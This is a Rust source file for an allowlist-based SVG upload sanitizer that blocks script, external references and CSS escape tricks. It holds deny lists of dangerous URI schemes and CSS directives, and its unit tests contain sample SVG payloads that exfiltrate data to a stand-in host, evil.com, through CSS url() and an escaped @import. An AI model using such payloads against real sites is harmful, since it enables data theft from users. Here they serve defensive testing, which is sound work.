//! Strict allowlist-based SVG upload policy and XML/CSS sanitizer.

use crate::disk::MediaError;

/// Policy controlling how `image/svg+xml` uploads are handled.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum SvgUploadPolicy {
    /// Reject all SVG uploads even if `image/svg+xml` appears in `allowed_mime_types`.
    #[default]
    Reject,
    /// Permit allowlisted SVG uploads only after strict element/attribute/namespace allowlist
    /// validation, XSS/XXE/CSS-escape blocking, and XML comment stripping.
    Sanitize,
}

/// Strictly validates and sanitizes SVG bytes using an explicit element, namespace, and attribute
/// safety allowlist.
///
/// Fails loud on:
/// - NUL bytes, invalid UTF-8, unclosed comments/tags/quotes, or malformed XML names (including
///   HTML5 `/`-delimited tag bypasses such as `<img/onerror=...>` or `<script/src=.../>`).
/// - Any XML declaration (`<!DOCTYPE`, `<!ENTITY`, `<![CDATA[`) or non-`<?xml` processing
///   instruction.
/// - Any element outside the static vector SVG allowlist (blocking `<script>`, `<foreignObject>`,
///   `<iframe>`, `<object>`, `<embed>`, `<image>`, `<feImage>`, `<animate*>`, `<set>`, `<handler>`,
///   HTML elements, etc.).
/// - Non-SVG XML namespaces (only `http://www.w3.org/2000/svg` and `http://www.w3.org/1999/xlink`
///   are permitted).
/// - Event handler attributes (`on*`), `xml:base`, `src`/`poster`/`action`/`formaction`, external
///   `href`/`xlink:href` URLs, dangerous URI schemes (even multi-entity encoded), and CSS
///   backslash escapes (`\`), `@import`, `expression(`, or external `url(...)` references.
pub fn sanitize_svg_bytes(bytes: &[u8]) -> Result<Vec<u8>, MediaError> {
    if bytes.contains(&0) {
        return Err(MediaError::UnsafeSvg("SVG contains NUL bytes".to_owned()));
    }
    let raw = std::str::from_utf8(bytes)
        .map_err(|err| MediaError::UnsafeSvg(format!("SVG is not valid UTF-8: {err}")))?;
    let trimmed = raw.strip_prefix('\u{FEFF}').unwrap_or(raw);

    // Strip XML comments first so split tokens across comments cannot bypass checks.
    let without_comments = strip_xml_comments(trimmed)?;
    let lower_raw = without_comments.to_ascii_lowercase();
    let decoded_lower = decode_xml_entities_recursive(&without_comments).to_ascii_lowercase();

    for candidate in [&lower_raw, &decoded_lower] {
        if candidate.contains("<!doctype") {
            return Err(MediaError::UnsafeSvg(
                "<!DOCTYPE> declarations are forbidden in SVG uploads".to_owned(),
            ));
        }
        if candidate.contains("<!entity") {
            return Err(MediaError::UnsafeSvg(
                "<!ENTITY> declarations are forbidden in SVG uploads".to_owned(),
            ));
        }
        if candidate.contains("<?xml-stylesheet") || candidate.contains("<?import") {
            return Err(MediaError::UnsafeSvg(
                "external XML processing instructions are forbidden in SVG uploads".to_owned(),
            ));
        }
    }

    // Walk every XML tag using a quote-aware scanner so `>` inside quoted attribute values never
    // splits a tag prematurely.
    let mut saw_svg_root = false;
    let mut in_style_element = false;
    let mut style_content_start: Option<usize> = None;
    let mut cursor = 0usize;
    let src = without_comments.as_str();

    while let Some(rel_start) = src[cursor..].find('<') {
        let start = cursor + rel_start;

        let end = find_xml_tag_end(src, start)?;
        let tag_body = &src[start + 1..end];
        let tag_trimmed = tag_body.trim();

        if tag_trimmed.is_empty() {
            return Err(MediaError::UnsafeSvg("empty XML tag `<>`".to_owned()));
        }

        if in_style_element {
            let is_closing = tag_trimmed.starts_with('/');
            if !is_closing {
                return Err(MediaError::UnsafeSvg(
                    "nested elements are forbidden inside `<style>`".to_owned(),
                ));
            }
            let inner = tag_trimmed.strip_prefix('/').unwrap_or("").trim();
            let raw_tag_name = inner
                .split(|c: char| c.is_ascii_whitespace())
                .next()
                .unwrap_or("");
            if !is_valid_xml_qname(raw_tag_name) {
                return Err(MediaError::UnsafeSvg(format!(
                    "invalid XML tag name `{raw_tag_name}`"
                )));
            }
            let local_name = raw_tag_name
                .rsplit_once(':')
                .map_or(raw_tag_name, |(_, local)| local)
                .to_ascii_lowercase();
            let trailing = inner.get(raw_tag_name.len()..).unwrap_or("").trim();
            if local_name != "style" || !trailing.is_empty() {
                return Err(MediaError::UnsafeSvg(
                    "nested elements are forbidden inside `<style>`".to_owned(),
                ));
            }
            if let Some(style_start) = style_content_start.take() {
                validate_css_payload(&src[style_start..start], "<style> element")?;
            }
            in_style_element = false;
            cursor = end + 1;
            continue;
        }

        if tag_trimmed.starts_with('?') {
            if !tag_trimmed.ends_with('?') {
                return Err(MediaError::UnsafeSvg(
                    "malformed XML processing instruction".to_owned(),
                ));
            }
            let pi_inner = tag_trimmed
                .strip_prefix('?')
                .and_then(|s| s.strip_suffix('?'))
                .unwrap_or("")
                .trim();
            let pi_name = pi_inner
                .split(|c: char| c.is_ascii_whitespace())
                .next()
                .unwrap_or("")
                .to_ascii_lowercase();
            if pi_name != "xml" {
                return Err(MediaError::UnsafeSvg(format!(
                    "disallowed processing instruction `<{tag_trimmed}>`"
                )));
            }
            let pi_attrs = pi_inner.get(pi_name.len()..).unwrap_or("").trim();
            validate_xml_declaration_attributes(pi_attrs)?;
            cursor = end + 1;
            continue;
        }

        if tag_trimmed.starts_with('!') {
            return Err(MediaError::UnsafeSvg(
                "XML declarations/CDATA blocks are forbidden in SVG uploads".to_owned(),
            ));
        }

        let is_closing = tag_trimmed.starts_with('/');
        let is_self_closing = !is_closing && tag_trimmed.ends_with('/');
        let inner = if is_closing {
            tag_trimmed.strip_prefix('/').unwrap_or("").trim()
        } else if is_self_closing {
            tag_trimmed.strip_suffix('/').unwrap_or("").trim()
        } else {
            tag_trimmed
        };

        // Parse tag name strictly up to whitespace, rejecting any `/` or invalid XML name char.
        let raw_tag_name = inner
            .split(|c: char| c.is_ascii_whitespace())
            .next()
            .unwrap_or("");
        if !is_valid_xml_qname(raw_tag_name) {
            return Err(MediaError::UnsafeSvg(format!(
                "invalid XML tag name `{raw_tag_name}`"
            )));
        }

        let local_name = raw_tag_name
            .rsplit_once(':')
            .map_or(raw_tag_name, |(_, local)| local)
            .to_ascii_lowercase();

        if !is_allowed_svg_element(&local_name) {
            return Err(MediaError::UnsafeSvg(format!(
                "disallowed SVG element `<{local_name}>`"
            )));
        }

        if is_closing {
            let trailing = inner.get(raw_tag_name.len()..).unwrap_or("").trim();
            if !trailing.is_empty() {
                return Err(MediaError::UnsafeSvg(format!(
                    "unexpected tokens inside closing tag `</{raw_tag_name}>`"
                )));
            }
            if local_name == "style" {
                in_style_element = false;
            }
        } else {
            if local_name == "svg" {
                saw_svg_root = true;
            }
            let attrs_slice = inner.get(raw_tag_name.len()..).unwrap_or("").trim();
            validate_svg_tag_attributes(attrs_slice)?;
            if local_name == "style" && !is_self_closing {
                in_style_element = true;
                style_content_start = Some(end + 1);
            }
        }

        cursor = end + 1;
    }

    if in_style_element {
        return Err(MediaError::UnsafeSvg(
            "unclosed `<style>` element in SVG".to_owned(),
        ));
    }

    if !saw_svg_root {
        return Err(MediaError::UnsafeSvg(
            "SVG payload does not contain a root `<svg>` element".to_owned(),
        ));
    }

    // Defense-in-depth scan over decoded document text for dangerous URI schemes.
    let collapsed = collapse_ascii_ws_and_controls(&decoded_lower);
    for forbidden in [
        "javascript:",
        "vbscript:",
        "data:text/html",
        "data:image/svg+xml",
        "data:application/xhtml",
        "expression(",
        "@import",
    ] {
        if collapsed.contains(forbidden) {
            return Err(MediaError::UnsafeSvg(format!(
                "forbidden directive `{forbidden}` in SVG content"
            )));
        }
    }

    let cleaned = without_comments.trim().to_owned();
    if cleaned.is_empty() {
        return Err(MediaError::UnsafeSvg(
            "SVG content is empty after sanitization".to_owned(),
        ));
    }

    Ok(cleaned.into_bytes())
}

/// Finds the closing `>` of an XML tag starting at `start`, respecting single- and double-quoted
/// attribute values and rejecting stray `<` or unterminated quotes/tags.
fn find_xml_tag_end(src: &str, start: usize) -> Result<usize, MediaError> {
    let bytes = src.as_bytes();
    let mut quote: Option<u8> = None;
    let mut i = start + 1;
    while i < bytes.len() {
        let b = bytes[i];
        match quote {
            Some(q) => {
                if b == q {
                    quote = None;
                }
            }
            None => match b {
                b'"' | b'\'' => quote = Some(b),
                b'>' => return Ok(i),
                b'<' => {
                    return Err(MediaError::UnsafeSvg(
                        "unexpected `<` inside XML tag".to_owned(),
                    ));
                }
                _ => {}
            },
        }
        i += 1;
    }
    if quote.is_some() {
        Err(MediaError::UnsafeSvg(
            "unterminated quoted attribute in XML tag".to_owned(),
        ))
    } else {
        Err(MediaError::UnsafeSvg(
            "malformed unclosed XML tag".to_owned(),
        ))
    }
}

fn strip_xml_comments(input: &str) -> Result<String, MediaError> {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(idx) = rest.find("<!--") {
        out.push_str(&rest[..idx]);
        let after = &rest[idx + 4..];
        let Some(end) = after.find("-->") else {
            return Err(MediaError::UnsafeSvg(
                "unclosed XML comment in SVG".to_owned(),
            ));
        };
        rest = &after[end + 3..];
    }
    out.push_str(rest);
    Ok(out)
}

/// Strict XML QName check (`local` or `prefix:local`), rejecting `/`, `=`, quotes, and whitespace.
fn is_valid_xml_qname(name: &str) -> bool {
    if name.is_empty() {
        return false;
    }
    let mut parts = name.split(':');
    let first = parts.next().unwrap_or("");
    if !is_valid_xml_ncname(first) {
        return false;
    }
    match parts.next() {
        None => true,
        Some(second) => is_valid_xml_ncname(second) && parts.next().is_none(),
    }
}

fn is_valid_xml_ncname(part: &str) -> bool {
    let mut bytes = part.bytes();
    let Some(first) = bytes.next() else {
        return false;
    };
    if !(first.is_ascii_alphabetic() || first == b'_') {
        return false;
    }
    bytes.all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.'))
}

/// Explicit allowlist of static vector SVG elements (no scripts, foreignObject, frames, images,
/// SMIL animations, or embedded HTML).
fn is_allowed_svg_element(local_name: &str) -> bool {
    matches!(
        local_name,
        "svg"
            | "g"
            | "defs"
            | "symbol"
            | "use"
            | "title"
            | "desc"
            | "metadata"
            | "path"
            | "circle"
            | "ellipse"
            | "rect"
            | "line"
            | "polyline"
            | "polygon"
            | "text"
            | "tspan"
            | "textpath"
            | "lineargradient"
            | "radialgradient"
            | "stop"
            | "clippath"
            | "mask"
            | "pattern"
            | "filter"
            | "fegaussianblur"
            | "feoffset"
            | "femerge"
            | "femergenode"
            | "feblend"
            | "fecolormatrix"
            | "fecomposite"
            | "fedropshadow"
            | "feflood"
            | "femorphology"
            | "feturbulence"
            | "marker"
            | "view"
            | "switch"
            | "a"
            | "style"
    )
}

fn validate_xml_declaration_attributes(attrs: &str) -> Result<(), MediaError> {
    for (name, _val) in parse_xml_attributes(attrs)? {
        if !matches!(name.as_str(), "version" | "encoding" | "standalone") {
            return Err(MediaError::UnsafeSvg(format!(
                "disallowed XML declaration attribute `{name}`"
            )));
        }
    }
    Ok(())
}

fn validate_svg_tag_attributes(attrs: &str) -> Result<(), MediaError> {
    for (attr_name, attr_value) in parse_xml_attributes(attrs)? {
        let attr_local = attr_name
            .rsplit_once(':')
            .map_or(attr_name.as_str(), |(_, local)| local);

        // Reject all `on*` inline event handler attributes (e.g. `onload`, `onclick`, `onerror`).
        if attr_local.len() >= 3 && attr_local.starts_with("on") {
            return Err(MediaError::UnsafeSvg(format!(
                "inline event handler attribute `{attr_name}` is forbidden"
            )));
        }

        // Reject attributes that load external resources or redirect base resolution.
        if matches!(
            attr_name.as_str(),
            "xml:base" | "src" | "poster" | "action" | "formaction" | "srcdoc" | "srcset" | "ping"
        ) || matches!(
            attr_local,
            "base" | "src" | "poster" | "action" | "formaction" | "srcdoc" | "srcset" | "ping"
        ) {
            return Err(MediaError::UnsafeSvg(format!(
                "attribute `{attr_name}` is forbidden in SVG uploads"
            )));
        }

        let decoded_val = decode_xml_entities_recursive(&attr_value);
        let decoded_trimmed = decoded_val.trim();

        // Restrict XML namespaces strictly to SVG and XLink (blocks `xmlns:xhtml`, etc.).
        if attr_name == "xmlns" || attr_name.starts_with("xmlns:") {
            if !matches!(
                decoded_trimmed,
                "http://www.w3.org/2000/svg" | "http://www.w3.org/1999/xlink"
            ) {
                return Err(MediaError::UnsafeSvg(format!(
                    "disallowed XML namespace `{decoded_trimmed}` on `{attr_name}`"
                )));
            }
            continue;
        }

        let collapsed = collapse_ascii_ws_and_controls(&decoded_trimmed.to_ascii_lowercase());
        for forbidden in [
            "javascript:",
            "vbscript:",
            "data:text/html",
            "data:image/svg+xml",
            "data:application/xhtml",
        ] {
            if collapsed.contains(forbidden) {
                return Err(MediaError::UnsafeSvg(format!(
                    "attribute `{attr_name}` contains forbidden URI scheme `{forbidden}`"
                )));
            }
        }

        // Restrict `href` / `xlink:href` to internal `#fragment` references only.
        if attr_local == "href" && !decoded_trimmed.is_empty() && !decoded_trimmed.starts_with('#')
        {
            return Err(MediaError::UnsafeSvg(format!(
                "external `{attr_name}` URLs are forbidden in SVG uploads"
            )));
        }

        // Inspect inline `style` attributes and presentation attributes that accept `url(...)`.
        if attr_local == "style" {
            validate_css_payload(decoded_trimmed, "style attribute")?;
        } else {
            let is_css_presentation_attr = matches!(
                attr_local,
                "fill"
                    | "stroke"
                    | "filter"
                    | "clip-path"
                    | "mask"
                    | "marker"
                    | "marker-start"
                    | "marker-mid"
                    | "marker-end"
                    | "cursor"
                    | "color"
                    | "stop-color"
                    | "flood-color"
                    | "lighting-color"
                    | "background"
                    | "background-image"
            );
            if is_css_presentation_attr && decoded_trimmed.contains('\\') {
                return Err(MediaError::UnsafeSvg(format!(
                    "CSS escape sequences are forbidden in `{attr_name}`"
                )));
            }
            if has_external_css_url(&decoded_trimmed.to_ascii_lowercase()) {
                return Err(MediaError::UnsafeSvg(format!(
                    "external `url(...)` reference in `{attr_name}` is forbidden"
                )));
            }
        }
    }

    Ok(())
}

/// Strictly parses XML attributes (`name="value"` or `name='value'`), rejecting malformed tokens,
/// unquoted attribute values, duplicate slashes, or invalid XML attribute names.
fn parse_xml_attributes(attrs: &str) -> Result<Vec<(String, String)>, MediaError> {
    let bytes = attrs.as_bytes();
    let mut i = 0;
    let mut parsed = Vec::new();

    while i < bytes.len() {
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }

        let name_start = i;
        while i < bytes.len() && !bytes[i].is_ascii_whitespace() && bytes[i] != b'=' {
            i += 1;
        }
        let raw_name = &attrs[name_start..i];
        if !is_valid_xml_qname(raw_name) {
            return Err(MediaError::UnsafeSvg(format!(
                "invalid XML attribute name `{raw_name}`"
            )));
        }

        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }

        if i >= bytes.len() || bytes[i] != b'=' {
            return Err(MediaError::UnsafeSvg(format!(
                "attribute `{raw_name}` must have a quoted value"
            )));
        }
        i += 1;

        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() || (bytes[i] != b'"' && bytes[i] != b'\'') {
            return Err(MediaError::UnsafeSvg(format!(
                "attribute `{raw_name}` value must be quoted"
            )));
        }
        let quote = bytes[i];
        i += 1;
        let val_start = i;
        while i < bytes.len() && bytes[i] != quote {
            i += 1;
        }
        if i >= bytes.len() {
            return Err(MediaError::UnsafeSvg(format!(
                "unterminated attribute value for `{raw_name}`"
            )));
        }
        let value = attrs[val_start..i].to_owned();
        i += 1;

        // Require whitespace or end-of-slice between consecutive attributes.
        if i < bytes.len() && !bytes[i].is_ascii_whitespace() {
            return Err(MediaError::UnsafeSvg(format!(
                "missing whitespace after attribute `{raw_name}`"
            )));
        }

        parsed.push((raw_name.to_ascii_lowercase(), value));
    }

    Ok(parsed)
}

/// Validates CSS inside `<style>` elements and `style="..."` attributes.
///
/// Rejects CSS backslash escapes (`\`) unconditionally so `u\72 l(...)` / `@\69 mport` cannot
/// obfuscate forbidden directives, plus blocks `@import`, `expression(`, dangerous URI schemes,
/// and any `url(...)` not targeting an internal `#fragment`.
fn validate_css_payload(raw_css: &str, context: &str) -> Result<(), MediaError> {
    let decoded = decode_xml_entities_recursive(raw_css);
    if decoded.contains('\\') {
        return Err(MediaError::UnsafeSvg(format!(
            "CSS backslash escapes are forbidden in {context}"
        )));
    }
    let lower = decoded.to_ascii_lowercase();
    let collapsed = collapse_ascii_ws_and_controls(&lower);
    for forbidden in [
        "@import",
        "expression(",
        "javascript:",
        "vbscript:",
        "data:",
        "behavior:",
        "-moz-binding",
    ] {
        if collapsed.contains(forbidden) {
            return Err(MediaError::UnsafeSvg(format!(
                "forbidden CSS directive `{forbidden}` in {context}"
            )));
        }
    }
    if has_external_css_url(&lower) || has_external_css_url(&collapsed) {
        return Err(MediaError::UnsafeSvg(format!(
            "external CSS `url(...)` reference is forbidden in {context}"
        )));
    }
    Ok(())
}

fn has_external_css_url(lower: &str) -> bool {
    let bytes = lower.as_bytes();
    let mut i = 0;
    while i + 3 < bytes.len() {
        if &bytes[i..i + 3] == b"url" {
            // Ensure `url` is not the suffix of an identifier like `curl(`.
            let preceded_by_ident = i > 0
                && (bytes[i - 1].is_ascii_alphanumeric()
                    || bytes[i - 1] == b'_'
                    || bytes[i - 1] == b'-');
            if !preceded_by_ident {
                let mut j = i + 3;
                while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                    j += 1;
                }
                if j < bytes.len() && bytes[j] == b'(' {
                    let after = lower[j + 1..].trim_start();
                    let target = after.trim_start_matches(['"', '\'']).trim_start();
                    if !target.starts_with('#') {
                        return true;
                    }
                }
            }
        }
        i += 1;
    }
    false
}

fn collapse_ascii_ws_and_controls(input: &str) -> String {
    input
        .chars()
        .filter(|c| !c.is_ascii_whitespace() && !c.is_control())
        .collect()
}

fn decode_xml_entities_recursive(input: &str) -> String {
    let mut current = decode_xml_entities(input);
    for _ in 0..2 {
        let next = decode_xml_entities(&current);
        if next == current {
            break;
        }
        current = next;
    }
    current
}

fn decode_xml_entities(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(amp) = rest.find('&') {
        out.push_str(&rest[..amp]);
        let after_amp = &rest[amp + 1..];
        if let Some(semi) = after_amp.find(';') {
            let entity = &after_amp[..semi];
            if let Some(decoded_char) = decode_single_entity(entity) {
                out.push(decoded_char);
                rest = &after_amp[semi + 1..];
                continue;
            }
        }
        out.push('&');
        rest = after_amp;
    }
    out.push_str(rest);
    out
}

fn decode_single_entity(entity: &str) -> Option<char> {
    if let Some(hex) = entity.strip_prefix("#x").or_else(|| entity.strip_prefix("#X")) {
        let trimmed = hex.trim_start_matches('0');
        let code = if trimmed.is_empty() {
            0
        } else {
            u32::from_str_radix(trimmed, 16).ok()?
        };
        return char::from_u32(code);
    }
    if let Some(dec) = entity.strip_prefix('#') {
        let trimmed = dec.trim_start_matches('0');
        let code = if trimmed.is_empty() {
            0
        } else {
            trimmed.parse::<u32>().ok()?
        };
        return char::from_u32(code);
    }
    match entity.to_ascii_lowercase().as_str() {
        "amp" => Some('&'),
        "lt" => Some('<'),
        "gt" => Some('>'),
        "quot" => Some('"'),
        "apos" => Some('\''),
        "colon" => Some(':'),
        "tab" => Some('\t'),
        "newline" => Some('\n'),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rejects_nested_elements_inside_style_tag_bypass() {
        let payload = br#"<svg xmlns="http://www.w3.org/2000/svg"><style><g/>rect { fill: url(https://evil.com/exfil); } @\69mport "https://evil.com/x.css";</style></svg>"#;
        let err = sanitize_svg_bytes(payload).expect_err("nested tag inside <style> must be rejected");
        assert!(
            matches!(err, MediaError::UnsafeSvg(_)),
            "expected UnsafeSvg error, got: {err:?}"
        );
    }

    #[test]
    fn rejects_css_backslash_escape_in_presentation_attributes() {
        let payload = br#"<svg xmlns="http://www.w3.org/2000/svg"><rect fill="u\72l(https://evil.com/leak)" width="10" height="10"/></svg>"#;
        let err = sanitize_svg_bytes(payload)
            .expect_err("CSS backslash escape in fill attribute must be rejected");
        assert!(
            matches!(err, MediaError::UnsafeSvg(_)),
            "expected UnsafeSvg error, got: {err:?}"
        );
    }
}
